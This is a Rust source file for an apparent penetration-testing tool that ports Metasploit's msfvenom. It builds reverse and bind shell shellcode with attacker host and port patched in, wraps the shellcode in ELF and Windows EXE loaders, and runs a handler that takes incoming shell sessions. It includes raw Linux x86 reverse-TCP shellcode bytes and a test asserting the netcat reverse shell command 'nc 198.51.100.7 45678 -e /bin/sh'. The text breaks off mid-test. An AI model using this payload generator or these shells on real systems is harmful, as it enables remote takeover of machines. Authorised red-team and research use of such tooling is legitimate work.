//! Native Metasploit-compatible payload generation and reverse handler.
//!
//! Payload byte templates and option layouts are ported from
//! rapid7/metasploit-framework `modules/payloads/singles/...` (BSD-3-Clause,
//! see `LICENSE.msf`) and `data/templates/`. The generated catalog covers all
//! 325 upstream single payloads: supported entries reproduce Metasploit 6.5.9
//! byte-for-byte against the 5-vector oracle in `tests/vectors.json`,
//! unsupported entries carry an explicit reason. No Ruby, no Metasploit
//! install, no subprocess.

mod catalog;

use anyhow::{anyhow, bail, Context, Result};
use base64::Engine as _;
use catalog::{Append, ElfTpl, Entry, Field, Kind};
use std::fmt::Write as _;
use std::io::{self, Read, Write};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, Shutdown, TcpListener, TcpStream};
use std::time::Duration;

/// Default payload for `redhawk msfvenom` when `-p` is omitted.
pub const DEFAULT_PAYLOAD: &str = "windows/x64/shell_reverse_tcp";

/// Output formats: three binary containers plus text encodings.
pub const FORMATS: &[&str] = &[
    "raw", "elf", "exe", "c", "csharp", "python", "bash", "hex", "base64",
];

const TPL_ELF_X64: &[u8] = include_bytes!("tpl_elf_x64.bin");
const TPL_ELF_X86: &[u8] = include_bytes!("tpl_elf_x86.bin");
const STUB_X64: &[u8] = include_bytes!("stub_x64.exe");
const STUB_MARKER: &[u8] = b"RHSC0001MARKER!!";
const STUB_SLOT: usize = 8192;

pub enum Output {
    Binary(Vec<u8>),
    Text(String),
}

/// Per-payload options. `None` fields fall back to the upstream module
/// default recorded in the catalog (`TAG`, `SCOPEID`, `SHELL`, `ARGV0`).
#[derive(Clone, Debug, Default)]
pub struct Options {
    pub lhost: String,
    pub lport: u16,
    pub rhost: Option<String>,
    pub ahost: Option<String>,
    pub cport: Option<u16>,
    pub cmd: Option<String>,
    pub exitfunc: Option<String>,
    pub tag: Option<String>,
    pub shell: Option<String>,
    pub argv0: Option<String>,
    pub dll: Option<String>,
    pub scopeid: Option<u32>,
    pub shellpath: Option<String>,
}

/// Catalog listing for CLI help / `msfvenom --list`.
pub struct PayloadInfo {
    pub name: &'static str,
    pub display: &'static str,
    pub arch: &'static str,
    pub platform: &'static str,
    pub supported: bool,
    pub reason: &'static str,
}

pub fn payloads() -> impl Iterator<Item = PayloadInfo> {
    catalog::ENTRIES.iter().map(|e| PayloadInfo {
        name: e.name,
        display: e.display,
        arch: e.arch,
        platform: e.platform,
        supported: e.kind != Kind::Unsupported,
        reason: e.reason,
    })
}

fn raw_entry(name: &str) -> Option<&'static Entry> {
    catalog::ENTRIES.iter().copied().find(|e| e.name == name)
}

fn lookup(name: &str) -> Result<&'static Entry> {
    let e = raw_entry(name)
        .ok_or_else(|| anyhow!("unknown payload: {name}\nsee `redhawk msfvenom --list`"))?;
    if e.kind == Kind::Unsupported {
        bail!(
            "unsupported payload: {name}: {}\nsee `redhawk msfvenom --list`",
            e.reason
        );
    }
    Ok(e)
}

pub fn is_supported(name: &str) -> bool {
    raw_entry(name).is_some_and(|e| e.kind != Kind::Unsupported)
}

pub fn is_bind(name: &str) -> bool {
    name.contains("bind")
}

pub fn is_windows(name: &str) -> bool {
    name.starts_with("windows/")
}

pub fn default_format(name: &str) -> &'static str {
    raw_entry(name).map_or("raw", |e| e.default_fmt)
}

fn text_has(tpl: &[u8], marker: &[u8]) -> bool {
    tpl.windows(marker.len()).any(|w| w == marker)
}

fn marker(e: &Entry, key: &str) -> bool {
    let mut m = Vec::with_capacity(key.len() + 2);
    m.push(0x1f);
    m.extend_from_slice(key.as_bytes());
    m.push(0x1f);
    e.kind == Kind::Text && text_has(e.template, &m)
}

fn field_used(e: &Entry, field: Field, marker_key: &str) -> bool {
    e.patches.iter().any(|p| p.field == field) || marker(e, marker_key)
}

fn uses_lport(e: &Entry) -> bool {
    field_used(e, Field::LPort, "LPORT")
}

fn uses_cport(e: &Entry) -> bool {
    field_used(e, Field::CPort, "CPORT")
}

fn uses_cmd(e: &Entry) -> bool {
    e.kind == Kind::Builtin || e.append == Append::Cmd || marker(e, "CMD")
}

fn entry_requires_port(e: &Entry) -> bool {
    if e.kind == Kind::Builtin {
        return true;
    }
    uses_lport(e) || (uses_cport(e) && e.cport_default == 0)
}

fn entry_has_host_field(e: &Entry) -> bool {
    e.kind == Kind::Builtin
        || field_used(e, Field::LHost, "LHOST")
        || field_used(e, Field::RHost, "RHOST")
        || field_used(e, Field::AHost, "AHOST")
}

/// LHost is required; RHost (a bind address) is optional and defaults to
/// 0.0.0.0; AHost is a required allow-list address.
fn entry_requires_host(e: &Entry) -> bool {
    e.kind == Kind::Builtin
        || field_used(e, Field::LHost, "LHOST")
        || field_used(e, Field::AHost, "AHOST")
}

/// Validate that every explicitly supplied optional field is actually read by
/// the payload, so a CLI flag is never silently ignored.
fn validate_options(entry: &Entry, o: &Options) -> Result<()> {
    let checks: [(&str, bool, bool); 11] = [
        ("RHOST", o.rhost.is_some(), field_used(entry, Field::RHost, "RHOST")),
        ("AHOST", o.ahost.is_some(), field_used(entry, Field::AHost, "AHOST")),
        ("CPORT", o.cport.is_some(), uses_cport(entry)),
        ("CMD", o.cmd.is_some(), uses_cmd(entry)),
        (
            "EXITFUNC",
            o.exitfunc.is_some(),
            field_used(entry, Field::ExitNew, "EXITFUNC")
                || field_used(entry, Field::ExitXpfw, "EXITFUNC"),
        ),
        ("TAG", o.tag.is_some(), field_used(entry, Field::Tag, "TAG")),
        ("SHELL", o.shell.is_some(), field_used(entry, Field::Shell, "SHELL")),
        ("ARGV0", o.argv0.is_some(), field_used(entry, Field::Argv0, "ARGV0")),
        ("SCOPEID", o.scopeid.is_some(), field_used(entry, Field::ScopeId, "SCOPEID")),
        ("DLL", o.dll.is_some(), entry.append == Append::Dll),
        ("SHELLPATH", o.shellpath.is_some(), marker(entry, "ShellPath")),
    ];
    for (name, given, used) in checks {
        if given && !used {
            bail!("{name} is not used by payload {}", entry.name);
        }
    }
    Ok(())
}

/// True when the payload needs LHOST/AHOST supplied (RHost is optional).
pub fn requires_host(name: &str) -> bool {
    raw_entry(name).is_some_and(entry_requires_host)
}

/// True when the payload needs a port supplied (CPORT-only payloads with a
/// built-in default do not).
pub fn requires_port(name: &str) -> bool {
    raw_entry(name).is_some_and(entry_requires_port)
}

/// True when the payload reads any host field (-l/--rhost/--ahost accepted).
pub fn accepts_host(name: &str) -> bool {
    raw_entry(name).is_some_and(entry_has_host_field)
}

/// True when the payload reads LPORT or CPORT (-P/--cport accepted).
pub fn accepts_port(name: &str) -> bool {
    raw_entry(name).is_some_and(|e| {
        e.kind == Kind::Builtin || uses_lport(e) || uses_cport(e)
    })
}

/// Verify the payload exists and is supported before target parsing.
pub fn check(name: &str) -> Result<()> {
    lookup(name).map(|_| ())
}

fn host_need(entry: &Entry, field: Field) -> usize {
    let mut need: usize = 0;
    for p in entry.patches {
        if p.field == field {
            need = need.max(p.start as usize + p.len as usize);
        }
    }
    if need > 4 {
        16
    } else {
        4
    }
}

fn host_bytes(spec: &str, want_v6: bool, what: &str) -> Result<Vec<u8>> {
    let ip: IpAddr = spec
        .trim()
        .parse()
        .map_err(|_| anyhow!("{what} must be an IP address, got {spec:?}"))?;
    match (ip, want_v6) {
        (IpAddr::V4(v), false) => Ok(v.octets().to_vec()),
        (IpAddr::V6(v), true) => Ok(v.octets().to_vec()),
        // Upstream Payload#substitute_vars maps IPv4 to fe80::5efe:a.b.c.d
        // for ADDR6 offsets.
        (IpAddr::V4(v), true) => {
            let o = v.octets();
            let mapped: Ipv6Addr = format!("fe80::5efe:{}.{}.{}.{}", o[0], o[1], o[2], o[3])
                .parse()
                .map_err(|_| anyhow!("{what}: IPv4-to-IPv6 mapping failed"))?;
            Ok(mapped.octets().to_vec())
        }
        (IpAddr::V6(_), false) => {
            bail!("{what} must be an IPv4 address for this payload, got {spec:?}")
        }
    }
}

fn exit_hash(xpfw: bool, exitfunc: Option<&str>) -> Result<u32> {
    let name = exitfunc.unwrap_or("process");
    let table: [(&str, u32); 4] = if xpfw {
        [
            ("process", 0x73e2_d87e),
            ("thread", 0x60e0_ceef),
            ("seh", 0x5f04_8af0),
            ("none", 0xf8e8_d42e),
        ]
    } else {
        [
            ("process", 0x689f_64cd),
            ("thread", 0xf031_db9b),
            ("seh", 0x1d39_9cd0),
            ("none", 0xf8e8_d42e),
        ]
    };
    table
        .iter()
        .find(|(k, _)| *k == name)
        .map(|(_, v)| *v)
        .ok_or_else(|| anyhow!("EXITFUNC must be process, thread, seh or none, got {name:?}"))
}

fn host_field(entry: &Entry, o: &Options, field: Field) -> Result<Vec<u8>> {
    let (raw, what) = match field {
        Field::LHost => (o.lhost.as_str(), "lhost"),
        Field::RHost => (o.rhost.as_deref().unwrap_or(&o.lhost), "rhost"),
        Field::AHost => (
            o.ahost
                .as_deref()
                .or(o.rhost.as_deref())
                .unwrap_or(&o.lhost),
            "ahost",
        ),
        _ => unreachable!(),
    };
    host_bytes(raw, host_need(entry, field) > 4, what)
}

fn padded_field(s: &str, what: &str) -> Result<Vec<u8>> {
    if s.len() >= 16 {
        bail!("{what} must be under 16 bytes, got {}", s.len());
    }
    let mut out = vec![0u8; 16];
    out[..s.len()].copy_from_slice(s.as_bytes());
    Ok(out)
}

fn field_data(entry: &Entry, o: &Options, field: Field) -> Result<Vec<u8>> {
    Ok(match field {
        Field::LHost | Field::RHost | Field::AHost => host_field(entry, o, field)?,
        Field::LPort => o.lport.to_be_bytes().to_vec(),
        Field::CPort => o
            .cport
            .or(if o.lport != 0 { Some(o.lport) } else { None })
            .unwrap_or(entry.cport_default)
            .to_be_bytes()
            .to_vec(),
        Field::ExitNew => exit_hash(false, o.exitfunc.as_deref())?.to_le_bytes().to_vec(),
        Field::ExitXpfw => exit_hash(true, o.exitfunc.as_deref())?.to_le_bytes().to_vec(),
        Field::Tag => o
            .tag
            .as_deref()
            .unwrap_or(entry.tag_default)
            .as_bytes()
            .to_vec(),
        Field::ScopeId => o
            .scopeid
            .unwrap_or(entry.scopeid_default)
            .to_le_bytes()
            .to_vec(),
        Field::Shell => padded_field(o.shell.as_deref().unwrap_or("/bin/sh"), "SHELL")?,
        Field::Argv0 => padded_field(o.argv0.as_deref().unwrap_or("sh"), "ARGV0")?,
    })
}

fn resolve_binary(entry: &Entry, o: &Options) -> Result<Vec<u8>> {
    let mut buf = entry.template.to_vec();
    for p in entry.patches {
        let data = field_data(entry, o, p.field)?;
        let start = p.start as usize;
        let len = p.len as usize;
        if p.field == Field::Tag && data.len() != len {
            bail!(
                "TAG for {} must be exactly {len} bytes, got {}",
                entry.name,
                data.len()
            );
        }
        if start + len > data.len() {
            bail!("internal catalog error: short field for {}", entry.name);
        }
        let mut chunk = data[start..start + len].to_vec();
        if p.rev {
            chunk.reverse();
        }
        let off = p.off as usize;
        if off + len > buf.len() {
            bail!("internal catalog error: patch out of range for {}", entry.name);
        }
        buf[off..off + len].copy_from_slice(&chunk);
    }
    match entry.append {
        Append::None => {}
        Append::Cmd => {
            let cmd = o.cmd.as_deref().unwrap_or(entry.cmd_default);
            buf.extend_from_slice(cmd.as_bytes());
            buf.push(0);
        }
        Append::Dll => {
            let dll = o
                .dll
                .as_deref()
                .ok_or_else(|| anyhow!("DLL=<path> is required for {}", entry.name))?;
            buf.extend_from_slice(dll.as_bytes());
            buf.push(0);
        }
    }
    Ok(buf)
}

/// Text payloads store `\x1fOPTION\x1f` markers in their upstream template.
fn resolve_text(entry: &Entry, o: &Options) -> Result<Vec<u8>> {
    let tpl = entry.template;
    let mut out = Vec::with_capacity(tpl.len() + 64);
    let mut i = 0;
    while i < tpl.len() {
        if tpl[i] == 0x1f {
            if let Some(rel) = tpl[i + 1..].iter().position(|&b| b == 0x1f) {
                let name = &tpl[i + 1..i + 1 + rel];
                let val = match name {
                    b"LHOST" => o.lhost.clone(),
                    b"RHOST" => o.rhost.clone().unwrap_or_else(|| o.lhost.clone()),
                    b"AHOST" => o
                        .ahost
                        .clone()
                        .or_else(|| o.rhost.clone())
                        .unwrap_or_else(|| o.lhost.clone()),
                    b"LPORT" => o.lport.to_string(),
                    b"CPORT" => o.cport.unwrap_or(o.lport).to_string(),
                    b"CMD" => o
                        .cmd
                        .clone()
                        .unwrap_or_else(|| entry.cmd_default.to_string()),
                    b"ShellPath" => o
                        .shellpath
                        .clone()
                        .unwrap_or_else(|| entry.shellpath_default.to_string()),
                    other => bail!(
                        "unknown template option {} in {}",
                        String::from_utf8_lossy(other),
                        entry.name
                    ),
                };
                out.extend_from_slice(val.as_bytes());
                i += rel + 2;
                continue;
            }
        }
        out.push(tpl[i]);
        i += 1;
    }
    Ok(out)
}

/// Linux x86 reverse_tcp is generated, not a fixed template: socket/dup2/
/// connect, then `push` the padded CMD bytes and `execve`.
fn linux_x86_reverse_tcp(ip: Ipv4Addr, port: u16, shell: &str) -> Vec<u8> {
    let mut out = vec![
        0x31, 0xdb, 0xf7, 0xe3, 0x53, 0x43, 0x53, 0x6a, 0x02, 0x89, 0xe1, 0xb0, 0x66, 0xcd, 0x80,
        0x93, 0x59, 0xb0, 0x3f, 0xcd, 0x80, 0x49, 0x79, 0xf9,
    ];
    out.push(0x68);
    out.extend_from_slice(&ip.octets());
    out.extend_from_slice(&[0x68, 0x02, 0x00]);
    out.extend_from_slice(&port.to_be_bytes());
    out.extend_from_slice(&[
        0x89, 0xe1, 0xb0, 0x66, 0x50, 0x51, 0x53, 0xb3, 0x03, 0x89, 0xe1, 0xcd, 0x80, 0x52,
    ]);
    let rem = shell.len() % 4;
    let pad = if rem == 0 { 0 } else { 4 - rem };
    let padded = format!("{}{shell}", "/".repeat(pad));
    for chunk in padded.as_bytes().chunks(4).rev() {
        out.push(0x68);
        out.extend_from_slice(chunk);
    }
    out.extend_from_slice(&[
        0x89, 0xe3, 0x52, 0x53, 0x89, 0xe1, 0xb0, 0x0b, 0xcd, 0x80,
    ]);
    out
}

fn resolve_shellcode(entry: &Entry, o: &Options) -> Result<Vec<u8>> {
    validate_options(entry, o)?;
    if uses_cmd(entry) && o.cmd.is_none() && entry.cmd_default.is_empty() {
        bail!("--cmd <command> is required for {}", entry.name);
    }
    if entry_requires_port(entry) && o.lport == 0 {
        bail!("lport must be 1-65535");
    }
    match entry.kind {
        Kind::Offset | Kind::Fixed => resolve_binary(entry, o),
        Kind::Text => resolve_text(entry, o),
        Kind::Builtin => {
            let ip: Ipv4Addr = o
                .lhost
                .trim()
                .parse()
                .map_err(|_| anyhow!("lhost must be an IPv4 address for {}, got {:?}", entry.name, o.lhost))?;
            Ok(linux_x86_reverse_tcp(
                ip,
                o.lport,
                o.cmd.as_deref().unwrap_or(entry.cmd_default),
            ))
        }
        Kind::Unsupported => unreachable!(),
    }
}

/// Raw shellcode for a Metasploit payload name, with LHOST/LPORT patched in.
pub fn shellcode(name: &str, lhost: &str, lport: u16) -> Result<Vec<u8>> {
    shellcode_with(
        name,
        &Options {
            lhost: lhost.to_string(),
            lport,
            ..Options::default()
        },
    )
}

/// Raw shellcode with explicit payload options.
pub fn shellcode_with(name: &str, opts: &Options) -> Result<Vec<u8>> {
    let entry = lookup(name)?;
    resolve_shellcode(entry, opts)
}

/// Wrap shellcode in an ELF executable using upstream's loader templates.
fn wrap_elf(sc: &[u8], entry: &Entry) -> Result<Vec<u8>> {
    let x64 = match entry.elf_tpl {
        ElfTpl::X64 => true,
        ElfTpl::X86 => false,
        ElfTpl::None => bail!(
            "elf output requires a linux/x64 or linux/x86 payload, got {}",
            entry.name
        ),
    };
    let tpl = if x64 { TPL_ELF_X64 } else { TPL_ELF_X86 };
    let total = tpl.len() + sc.len();
    let mut out = tpl.to_vec();
    // p_memsz = p_filesz = whole image. Upstream's to_exe_elf double-counts
    // the appended code in p_memsz; equal sizes are the valid ELF layout.
    if x64 {
        out[0x60..0x68].copy_from_slice(&(total as u64).to_le_bytes());
        out[0x68..0x70].copy_from_slice(&(total as u64).to_le_bytes());
    } else {
        let total = u32::try_from(total).context("payload too large for ELF32")?;
        out[0x44..0x48].copy_from_slice(&total.to_le_bytes());
        out[0x48..0x4c].copy_from_slice(&total.to_le_bytes());
    }
    out.extend_from_slice(sc);
    Ok(out)
}

/// Wrap x64 Windows shellcode in the embedded loader stub: overwrite the
/// 8 KiB NOP slot (prefixed by STUB_MARKER) in place.
fn wrap_exe(sc: &[u8], entry: &Entry) -> Result<Vec<u8>> {
    if !entry.name.starts_with("windows/x64/") {
        bail!(
            "exe output supports windows/x64 payloads only, got {}; use raw or c for other payloads",
            entry.name
        );
    }
    if sc.len() > STUB_SLOT {
        bail!("payload too large for exe stub ({} > {STUB_SLOT})", sc.len());
    }
    let mut out = STUB_X64.to_vec();
    let pos = out
        .windows(STUB_MARKER.len())
        .position(|w| w == STUB_MARKER)
        .context("exe stub marker missing")?;
    out[pos..pos + sc.len()].copy_from_slice(sc);
    Ok(out)
}

fn hex(sc: &[u8]) -> String {
    let mut s = String::with_capacity(sc.len() * 4);
    for b in sc {
        let _ = write!(s, "\\x{b:02x}");
    }
    s
}

fn text_format(sc: &[u8], format: &str) -> Result<String> {
    Ok(match format {
        "c" => format!(
            "unsigned char buf[] =\n\"{}\";\n// length: {}\n",
            hex(sc),
            sc.len()
        ),
        "csharp" => {
            let mut s = String::with_capacity(sc.len() * 6);
            for (i, b) in sc.iter().enumerate() {
                if i > 0 {
                    s.push_str(", ");
                }
                let _ = write!(s, "0x{b:02x}");
            }
            format!("byte[] buf = new byte[{}] {{ {s} }};\n", sc.len())
        }
        "python" => format!(
            "buf =  b\"\"\nbuf += b\"{}\"\n",
            hex(sc)
        ),
        "bash" => format!("printf '{}' > payload.bin\n", hex(sc)),
        "hex" => sc.iter().map(|b| format!("{b:02x}")).collect(),
        "base64" => base64::engine::general_purpose::STANDARD.encode(sc),
        _ => bail!("unknown format: {format}\nformats: {}", FORMATS.join(", ")),
    })
}

/// Build the payload in the requested format (default from the catalog: exe
/// for windows/x64, elf for linux/x64 and linux/x86, raw otherwise).
pub fn build(name: &str, lhost: &str, lport: u16, format: Option<&str>) -> Result<Output> {
    build_with(
        name,
        &Options {
            lhost: lhost.to_string(),
            lport,
            ..Options::default()
        },
        format,
    )
}

/// Build the payload with explicit options.
pub fn build_with(name: &str, opts: &Options, format: Option<&str>) -> Result<Output> {
    let entry = lookup(name)?;
    let format = format
        .unwrap_or(entry.default_fmt)
        .to_ascii_lowercase();
    if !FORMATS.contains(&format.as_str()) {
        bail!("unknown format: {format}\nformats: {}", FORMATS.join(", "));
    }
    let sc = resolve_shellcode(entry, opts)?;
    Ok(match format.as_str() {
        "raw" => Output::Binary(sc),
        "elf" => Output::Binary(wrap_elf(&sc, entry)?),
        "exe" => Output::Binary(wrap_exe(&sc, entry)?),
        other => Output::Text(text_format(&sc, other)?),
    })
}

/// Minimal `multi/handler` equivalent for reverse shell payloads: bind on
/// `lhost:lport` (lhost must be a local IP; `0.0.0.0` for all interfaces),
/// accept sessions and bridge each socket to stdin/stdout. Blocking; Ctrl+C
/// stops it. Stdin EOF ends the handler after the current session closes.
pub fn run_handler(lhost: &str, lport: u16) -> Result<()> {
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::{Arc, Mutex};

    let bind: IpAddr = lhost
        .trim()
        .parse()
        .with_context(|| format!("handler -l must be an IP address, got {lhost:?}"))?;
    let bind = bind.to_string();
    let listener = TcpListener::bind((bind.as_str(), lport))
        .with_context(|| format!("bind {bind}:{lport}"))?;
    println!("[*] RedHawk handler listening on {bind}:{lport} (Ctrl+C to stop)");

    // One stdin reader for the whole run: it writes to whichever session is
    // current, so a closed session never leaves a second reader behind. The
    // socket is cloned under the lock and written outside it so a stalled
    // peer cannot block the accept loop.
    let current: Arc<Mutex<Option<TcpStream>>> = Arc::new(Mutex::new(None));
    let stdin_eof = Arc::new(AtomicBool::new(false));
    {
        let current = Arc::clone(&current);
        let stdin_eof = Arc::clone(&stdin_eof);
        std::thread::spawn(move || {
            let mut stdin = io::stdin();
            let mut buf = [0u8; 4096];
            loop {
                match stdin.read(&mut buf) {
                    Ok(0) | Err(_) => {
                        stdin_eof.store(true, Ordering::Relaxed);
                        return;
                    }
                    Ok(k) => {
                        let target = current
                            .lock()
                            .unwrap()
                            .as_ref()
                            .and_then(|s| s.try_clone().ok());
                        if let Some(mut stream) = target {
                            let _ = stream.write_all(&buf[..k]);
                            let _ = stream.flush();
                        }
                    }
                }
            }
        });
    }

    let mut n = 0usize;
    for stream in listener.incoming() {
        let stream = match stream {
            Ok(s) => s,
            Err(e) => {
                eprintln!("[!] accept failed: {e}");
                continue;
            }
        };
        n += 1;
        let peer = stream
            .peer_addr()
            .map(|a| a.to_string())
            .unwrap_or_else(|_| "?".into());
        println!("[*] session {n} opened from {peer}");
        let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
        *current.lock().unwrap() = Some(stream.try_clone()?);
        pump(stream)?;
        *current.lock().unwrap() = None;
        println!("[*] session {n} closed");
        if stdin_eof.load(Ordering::Relaxed) {
            break;
        }
    }
    Ok(())
}

fn pump(mut stream: TcpStream) -> Result<()> {
    let _ = stream.set_read_timeout(Some(Duration::from_millis(200)));
    let mut stdout = io::stdout();
    let mut buf = [0u8; 8192];
    loop {
        match stream.read(&mut buf) {
            Ok(0) => break,
            Ok(k) => {
                stdout.write_all(&buf[..k])?;
                stdout.flush()?;
            }
            Err(e)
                if e.kind() == io::ErrorKind::WouldBlock
                    || e.kind() == io::ErrorKind::TimedOut => {}
            Err(_) => break,
        }
    }
    let _ = stream.shutdown(Shutdown::Both);
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn patches_linux_x64_reverse_tcp() {
        let sc = shellcode("linux/x64/shell_reverse_tcp", "10.1.2.3", 0x1a2b).unwrap();
        assert_eq!(sc.len(), 74);
        assert_eq!(&sc[18..20], &[0x1a, 0x2b]);
        assert_eq!(&sc[20..24], &[10, 1, 2, 3]);
    }

    #[test]
    fn patches_windows_reverse_tcps() {
        let sc = shellcode("windows/x64/shell_reverse_tcp", "192.168.1.9", 4444).unwrap();
        assert_eq!(sc.len(), 460);
        assert_eq!(&sc[232..234], &4444u16.to_be_bytes());
        assert_eq!(&sc[234..238], &[192, 168, 1, 9]);
        assert_eq!(&sc[422..426], &0x689f_64cdu32.to_le_bytes()); // EXITFUNC=process
        let sc = shellcode("windows/shell_reverse_tcp", "192.168.1.9", 4444).unwrap();
        assert_eq!(sc.len(), 324);
        assert_eq!(&sc[197..199], &4444u16.to_be_bytes());
        assert_eq!(&sc[190..194], &[192, 168, 1, 9]);
        assert_eq!(&sc[294..298], &0x689f_64cdu32.to_le_bytes());
    }

    #[test]
    fn patches_bind_ports_and_exitfunc() {
        for (name, off, len, exit) in [
            ("linux/x64/shell_bind_tcp", 20, 86, 0),
            ("linux/x86/shell_bind_tcp", 21, 78, 0),
            ("windows/x64/shell_bind_tcp", 232, 505, 467),
            ("windows/shell_bind_tcp", 192, 328, 298),
        ] {
            let sc = shellcode(name, "ignored", 31337).unwrap();
            assert_eq!(sc.len(), len, "{name}");
            assert_eq!(&sc[off..off + 2], &31337u16.to_be_bytes(), "{name}");
            if exit > 0 {
                assert_eq!(&sc[exit..exit + 4], &0x689f_64cdu32.to_le_bytes(), "{name}");
            }
        }
    }

    #[test]
    fn exitfunc_variants_match_oracle_hashes() {
        for (name, xpfw) in [
            ("windows/shell_reverse_tcp", false),
            ("windows/shell_bind_tcp_xpfw", true),
        ] {
            for (func, hash) in [
                ("process", if xpfw { 0x73e2_d87eu32 } else { 0x689f_64cdu32 }),
                ("thread", if xpfw { 0x60e0_ceef } else { 0xf031_db9bu32 }),
                ("seh", if xpfw { 0x5f04_8af0 } else { 0x1d39_9cd0u32 }),
                ("none", 0xf8e8_d42eu32),
            ] {
                let sc = shellcode_with(
                    name,
                    &Options {
                        lhost: "127.0.0.1".into(),
                        lport: 4444,
                        exitfunc: Some(func.into()),
                        ..Options::default()
                    },
                )
                .unwrap();
                let off = if xpfw { 517 } else { 294 };
                assert_eq!(&sc[off..off + 4], &hash.to_le_bytes(), "{name} {func}");
            }
        }
        let bad = shellcode_with(
            "windows/shell_reverse_tcp",
            &Options {
                lhost: "127.0.0.1".into(),
                lport: 4444,
                exitfunc: Some("bogus".into()),
                ..Options::default()
            },
        );
        assert!(bad.is_err());
    }

    #[test]
    fn catalog_options_defaults_and_validation() {
        // CPORT-only payloads need no port and fall back to the module default.
        let sc = shellcode_with(
            "linux/x64/shell_find_port",
            &Options::default(),
        )
        .unwrap();
        assert_eq!(&sc[39..41], &36247u16.to_be_bytes());
        let sc = shellcode_with(
            "linux/x64/shell_find_port",
            &Options {
                lport: 1234,
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[39..41], &1234u16.to_be_bytes());
        let sc = shellcode_with(
            "linux/x64/shell_find_port",
            &Options {
                cport: Some(2345),
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[39..41], &2345u16.to_be_bytes());

        // SCOPEID defaults to 0; the oracle vectors override it to 7.
        let sc = shellcode_with(
            "linux/x64/shell_reverse_ipv6_tcp",
            &Options {
                lhost: "2001:db8::7".into(),
                lport: 4444,
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[86..90], &0u32.to_le_bytes());
        let sc = shellcode_with(
            "linux/x64/shell_reverse_ipv6_tcp",
            &Options {
                lhost: "2001:db8::7".into(),
                lport: 4444,
                scopeid: Some(7),
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[86..90], &7u32.to_le_bytes());

        // SHELL / ARGV0 slots are 16-byte zero-padded fields.
        let sc = shellcode_with(
            "linux/armle/shell_reverse_tcp",
            &Options {
                lhost: "10.0.0.5".into(),
                lport: 4444,
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[140..148], b"/bin/sh\0");
        assert_eq!(&sc[156..159], b"sh\0");
        let sc = shellcode_with(
            "linux/armle/shell_reverse_tcp",
            &Options {
                lhost: "10.0.0.5".into(),
                lport: 4444,
                shell: Some("/bin/bash".into()),
                argv0: Some("busybox".into()),
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(&sc[140..150], b"/bin/bash\0");
        assert_eq!(&sc[156..164], b"busybox\0");
        let too_long = shellcode_with(
            "linux/armle/shell_reverse_tcp",
            &Options {
                lhost: "10.0.0.5".into(),
                lport: 4444,
                shell: Some("x".repeat(16)),
                ..Options::default()
            },
        );
        assert!(too_long.is_err());

        // Text ShellPath defaults to upstream's /bin/sh.
        let sc = shellcode_with(
            "cmd/unix/reverse_netcat_gaping",
            &Options {
                lhost: "198.51.100.7".into(),
                lport: 45678,
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(sc, b"nc 198.51.100.7 45678 -e /bin/sh");
        let sc = shellcode_with(
            "cmd/unix/reverse_netcat_gaping",
            &Options {
                lhost: "198.51.100.7".into(),
                lport: 45678,
                shellpath: Some("sh".into()),
                ..Options::default()
            },
        )
        .unwrap();
        assert_eq!(sc, b"nc 198.51.100.7 45678 -e sh");

        // CMD is required when the module has no default, appended otherwise.
        assert!(shellcode_with("windows/x64/exec", &Options::default()).is_err());
        let sc = shellcode_with(
            "windows/x64/exec",
            &Options {
                cmd: Some("calc.exe".into()),
                ..Options::default()
            },
        )
        .unwrap();
        assert!(sc.ends_with(b"calc.exe\0"));
        assert!(shellcode_with("cmd/unix/generic", &Options::default()).is_err());
        assert_eq!(
            shellcode_with(
                "cmd/unix/generic",
                &Options {
                    cmd: Some("id".into()),
                    ..Options::default()
                }
            )
            .unwrap(),
            b"id"
        );

        // Options the payload does not read are rejected, never ignored.
        let unused = shellcode_with(
            "windows/x64/shell_reverse_tcp",
            &Options {
                lhost: "127.0.0.1".into(),
                lport: 4444,
                tag: Some("TAG".into()),
                ..Options::default()
            },
        );
        assert!(unused.is_err());
        assert!(shellcode_with(
            "osx/x64/shell_find_tag",
            &Options {
                cmd: Some("id".into()),
                ..Options::default()
            }
        )
        .is_err());
    }

    #[test]
    fn defaults_follow_platform() {
        assert_eq!(default_format("windows/x64/shell_reverse_tcp"), "exe");
        assert_eq!(default_format("windows/shell_reverse_tcp"), "raw");
        assert_eq!(default_format("linux/x64/shell_reverse_tcp"), "elf");
        let out = build("windows/shell_reverse_tcp", "127.0.0.1", 4444, None).unwrap();
        match out {
            Output::Binary(b) => assert_eq!(b.len(), 324),
            _ => panic!("binary expected"),
        }
        let out = build("linux/x64/shell_bind_tcp", "ignored", 4444, None).unwrap();
        match out {
            Output::Binary(b) => assert_eq!(&b[..4], b"\x7fELF"),
            _ => panic!("binary expected"),
        }
        assert!(run_handler("localhost", 4444).is_err());
        assert!(run_handler("192.168.1.300", 4444).is_err());
        assert!(run_handler("", 4444).is_err());
    }

    #[test]
    fn generates_linux_x86_reverse_tcp() {
        let sc = shellcode("linux/x86/shell_reverse_tcp", "10.0.0.5", 4444).unwrap();
        assert_eq!(&sc[..6], &[0x31, 0xdb, 0xf7, 0xe3, 0x53, 0x43]);
        assert_eq!(&sc[24..29], &[0x68, 10, 0, 0, 5]);
        assert_eq!(&sc[29..34], &[0x68, 0x02, 0x00, 0x11, 0x5c]);
        assert!(sc.windows(10).any(|w| w == b"\x68n/sh\x68//bi"));
        assert_eq!(&sc[sc.len() - 2..], &[0xcd, 0x80]);
        let custom = shellcode_with(
            "linux/x86/shell_reverse_tcp",
            &Options {
                lhost: "10.0.0.5".into(),
                lport: 4444,
                cmd: Some("id".into()),
                ..Options::default()
            },
        )
        .unwrap();
        assert!(custom.windows(5).any(|w| w == b"\x68//id"));
        assert!(!custom.windows(2).any(|w| w == b"/b"));
    }

    #[test]
    fn elf_format_patches_sizes() {
        let out = match build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("elf")).unwrap() {
            Output::Binary(b) => b,
            _ => panic!("binary expected"),
        };
